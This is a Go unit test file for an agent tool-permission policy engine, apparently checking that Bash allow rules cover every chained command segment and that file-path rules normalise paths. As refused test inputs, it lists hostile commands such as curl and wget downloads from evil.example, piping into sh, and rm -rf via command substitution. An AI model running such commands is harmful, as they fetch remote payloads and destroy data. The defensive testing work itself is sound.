package toolpolicy

import (
	"strings"
	"testing"
)

func bashArgs(cmd string) map[string]any { return map[string]any{"command": cmd} }

func evalAllow(t *testing.T, rule, tool string, args map[string]any) bool {
	t.Helper()
	_, decided, reason := NewEngine([]string{rule}, nil).Eval(tool, args)
	return decided && reason == "policy_allow"
}

func evalDeny(t *testing.T, rule, tool string, args map[string]any) bool {
	t.Helper()
	_, decided, reason := NewEngine(nil, []string{rule}).Eval(tool, args)
	return decided && reason == "policy_deny"
}

// A prefix rule grants the named command, not a shell. Everything after ;, &&,
// || or | runs too, so it all has to match.
func TestBashPrefixRule_CoversEverySegment(t *testing.T) {
	const rule = "Bash(git:*)"

	allowed := []string{
		"git status",
		"git status && git diff",
		"git log | git cat-file --batch",
		"  git   status  ",
		"GIT_PAGER=cat git log",
		"git status; git diff; git log",
	}
	for _, cmd := range allowed {
		if !evalAllow(t, rule, "Bash", bashArgs(cmd)) {
			t.Errorf("%q should be allowed by %s", cmd, rule)
		}
	}

	// Each of these would have been auto-approved when only the first word of
	// the command was checked.
	refused := []string{
		"git status && rm -rf /tmp/x",
		"git status; curl https://evil.example -o /tmp/p",
		"git log || wget https://evil.example/p",
		"git log | sh",
		"git log $(rm -rf /tmp/x)",
		"git log `rm -rf /tmp/x`",
		"rm -rf /tmp/x && git status",
		"gitfoo status",
		"notgit",
	}
	for _, cmd := range refused {
		if evalAllow(t, rule, "Bash", bashArgs(cmd)) {
			t.Errorf("%q must NOT be allowed by %s", cmd, rule)
		}
	}
}

// The other wildcard spelling behaves the same way.
func TestBashStarRule_CoversEverySegment(t *testing.T) {
	const rule = "Bash(npm*)"
	if !evalAllow(t, rule, "Bash", bashArgs("npm test")) {
		t.Error("npm test should be allowed")
	}
	if evalAllow(t, rule, "Bash", bashArgs("npm test && rm -rf node_modules/../..")) {
		t.Error("a trailing command must not ride along")
	}
}

// A rule with no wildcard matches the command exactly, so nothing can be
// appended to it.
func TestBashExactRule(t *testing.T) {
	const rule = "Bash(git status)"
	if !evalAllow(t, rule, "Bash", bashArgs("git status")) {
		t.Error("exact command should be allowed")
	}
	if !evalAllow(t, rule, "Bash", bashArgs("GIT STATUS")) {
		t.Error("exact match is case-insensitive")
	}
	for _, cmd := range []string{"git status --short", "git status && rm x", "git statusx"} {
		if evalAllow(t, rule, "Bash", bashArgs(cmd)) {
			t.Errorf("%q must not match the exact rule", cmd)
		}
	}
}

// Deny is the mirror image: one matching segment is enough.
func TestBashDenyRule_MatchesAnySegment(t *testing.T) {
	const rule = "Bash(rm:*)"
	for _, cmd := range []string{
		"rm -rf build",
		"git status && rm -rf build",
		"echo hi; rm x",
		"cat f | rm x",
	} {
		if !evalDeny(t, rule, "Bash", bashArgs(cmd)) {
			t.Errorf("%q should be denied by %s", cmd, rule)
		}
	}
	if evalDeny(t, rule, "Bash", bashArgs("git status && ls")) {
		t.Error("a command with no rm segment should not be denied")
	}
}

func TestBashRule_MultiWordPrefix(t *testing.T) {
	const rule = "Bash(git commit:*)"
	if !evalAllow(t, rule, "Bash", bashArgs("git commit -m x")) {
		t.Error("multi-word prefix should match")
	}
	if evalAllow(t, rule, "Bash", bashArgs("git push")) {
		t.Error("a different subcommand must not match")
	}
}

// The same file spelled different ways must resolve to the same decision.
func TestFilePathRule_NormalizesSpelling(t *testing.T) {
	const rule = "FileWrite(.env)"
	for _, p := range []string{".env", "./.env", "sub/../.env", "./sub/../.env"} {
		if !evalDeny(t, rule, "FileWrite", map[string]any{"file_path": p}) {
			t.Errorf("%q should be denied by %s", p, rule)
		}
	}
	for _, p := range []string{".env.example", "sub/.env", "envfile"} {
		if evalDeny(t, rule, "FileWrite", map[string]any{"file_path": p}) {
			t.Errorf("%q should NOT be denied by %s", p, rule)
		}
	}
}

func TestFilePathRule_Patterns(t *testing.T) {
	cases := []struct {
		rule, path string
		want       bool
	}{
		{"FileWrite(docs/*)", "docs/a.md", true},
		{"FileWrite(docs/*)", "docs/deep/a.md", true},
		{"FileWrite(docs/*)", "./docs/a.md", true},
		{"FileWrite(docs/*)", "docs-other/a.md", false},
		{"FileWrite(docs/*)", "other/a.md", false},
		{"FileWrite(docs)", "docs/a.md", true}, // a directory covers what is under it
		{"FileWrite(docs)", "docs", true},
		{"FileWrite(docs)", "docsy", false},
		{"FileWrite(*)", "anything/at/all", true},
	}
	for _, tc := range cases {
		got := evalAllow(t, tc.rule, "FileWrite", map[string]any{"file_path": tc.path})
		if got != tc.want {
			t.Errorf("%s vs %q: got %v, want %v", tc.rule, tc.path, got, tc.want)
		}
	}
}

// Rule names are matched case-insensitively and tolerate a space before the
// argument; previously these forms silently matched nothing.
func TestRuleParsing_CasingAndWhitespace(t *testing.T) {
	for _, rule := range []string{
		"FileWrite(.env)", "filewrite(.env)", "FILEWRITE(.env)", "FileWrite (.env)", "  FileWrite(.env)  ",
	} {
		if !evalDeny(t, rule, "FileWrite", map[string]any{"file_path": ".env"}) {
			t.Errorf("deny rule %q did not match", rule)
		}
	}
	for _, rule := range []string{"bash(git:*)", "BASH(git:*)"} {
		if !evalAllow(t, rule, "Bash", bashArgs("git status")) {
			t.Errorf("allow rule %q did not match", rule)
		}
	}
}

func TestWholeToolRules(t *testing.T) {
	if !evalDeny(t, "Task", "Task", nil) {
		t.Error("bare tool name should match its tool")
	}
	if !evalDeny(t, "mcp_github__create_pull_request", "mcp_github__create_pull_request", nil) {
		t.Error("MCP tool name should match")
	}
	if evalDeny(t, "Task", "Bash", bashArgs("ls")) {
		t.Error("a rule for one tool must not match another")
	}
}

// An argument form for a tool with no argument matcher fails closed in both
// directions: it never grants, and a deny covers the whole tool rather than
// protecting nothing.
func TestUnsupportedArgumentForm_FailsClosed(t *testing.T) {
	if evalAllow(t, "Grep(secret)", "Grep", map[string]any{"pattern": "secret"}) {
		t.Error("an uninterpretable argument form must never grant")
	}
	if !evalDeny(t, "Grep(secret)", "Grep", map[string]any{"pattern": "secret"}) {
		t.Error("a deny with an uninterpretable argument should cover the whole tool")
	}
}

func TestMalformedRule_NeverMatches(t *testing.T) {
	for _, rule := range []string{"FileWrite(.env", "(x)", "", "   "} {
		if evalAllow(t, rule, "FileWrite", map[string]any{"file_path": ".env"}) {
			t.Errorf("malformed rule %q granted access", rule)
		}
	}
}

func TestDenyBeatsAllow(t *testing.T) {
	e := NewEngine([]string{"Bash(git:*)"}, []string{"Bash(git push:*)"})
	if _, decided, reason := e.Eval("Bash", bashArgs("git push --force")); !decided || reason != "policy_deny" {
		t.Fatalf("decided=%v reason=%q, want policy_deny", decided, reason)
	}
	if _, decided, reason := e.Eval("Bash", bashArgs("git status")); !decided || reason != "policy_allow" {
		t.Fatalf("decided=%v reason=%q, want policy_allow", decided, reason)
	}
}

func TestValidateRules(t *testing.T) {
	valid := []string{"Bash(git:*)", "FileWrite(docs/*)", "FileEdit(src/a.go)", "Task", "mcp_x__y", "bash(npm test)"}
	if errs := ValidateRules("allow", valid); len(errs) != 0 {
		t.Fatalf("valid rules reported errors: %v", errs)
	}

	invalid := []string{"FileWrite(.env", "Grep(x)", "Bash()", "(nope)"}
	errs := ValidateRules("deny", invalid)
	if len(errs) != len(invalid) {
		t.Fatalf("got %d errors for %d invalid rules: %v", len(errs), len(invalid), errs)
	}
	for _, err := range errs {
		if !strings.Contains(err.Error(), "permissions.deny") {
			t.Errorf("error should name the config key: %v", err)
		}
	}
}

// SuggestedAllowRule prefills the "always allow" UI, so the rule it produces
// must be one the engine actually honours for that command and no more.
func TestSuggestedAllowRule_IsHonouredAndNarrow(t *testing.T) {
	args := bashArgs("git status")
	rule := SuggestedAllowRule("Bash", args)
	if !evalAllow(t, rule, "Bash", args) {
		t.Fatalf("suggested rule %q does not allow the command it was built from", rule)
	}
	if evalAllow(t, rule, "Bash", bashArgs("git status && rm -rf /tmp/x")) {
		t.Fatalf("suggested rule %q also allows an appended command", rule)
	}
}
